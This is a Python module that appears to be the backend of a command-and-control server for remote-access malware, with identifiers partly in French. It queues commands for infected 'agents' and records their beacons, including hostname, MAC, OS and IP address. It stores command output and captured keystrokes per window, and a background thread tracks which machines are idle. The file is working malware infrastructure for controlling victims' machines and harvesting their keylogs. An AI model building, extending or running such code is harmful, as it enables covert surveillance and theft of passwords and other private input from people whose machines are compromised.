import time
import threading
from typing import Dict, Optional

from .repository import (
    fetch_all_machines,
    fetch_machine,
    fetch_command_results,
    fetch_machine_sessions,
    insert_command_result,
    insert_keylog,
    update_idle_machines,
    upsert_machine,
)

pending_commands: Dict[str, str] = {}


def queue_agent_command(agent_id: str, commande: str) -> None:
    pending_commands[agent_id] = commande


def pop_queued_command(agent_id: str) -> Optional[str]:
    return pending_commands.pop(agent_id, None)


def refresh_statuses(timeout_seconds: int = 15) -> None:
    threshold = time.time() - timeout_seconds
    update_idle_machines(threshold)


def monitor_status_loop(interval_seconds: int = 5) -> None:
    while True:
        try:
            refresh_statuses()
        except Exception as exc:
            print(f'[!] Statut monitor failed: {exc}')
        time.sleep(interval_seconds)


def record_agent_beacon(agent_id: str, hostname: str, mac: str, os_ver: str, arch: str, ip_address: str) -> None:
    upsert_machine(agent_id, hostname, mac, os_ver, arch, ip_address)


def record_keylog(agent_id: str, fenetre: str, touche: str) -> None:
    insert_keylog(agent_id, fenetre, touche)


def record_result(agent_id: str, task_id: str, output: str, commande: str = '') -> None:
    insert_command_result(agent_id, task_id, commande, output)


def get_all_machines():
    return fetch_all_machines()


def get_machine(agent_id: str):
    return fetch_machine(agent_id)


def get_command_history(agent_id: str):
    return fetch_command_results(agent_id)


def get_keylogs(agent_id: str):
    return fetch_machine_sessions(agent_id)


def start_monitor_thread() -> threading.Thread:
    thread = threading.Thread(target=monitor_status_loop, daemon=True)
    thread.start()
    return thread
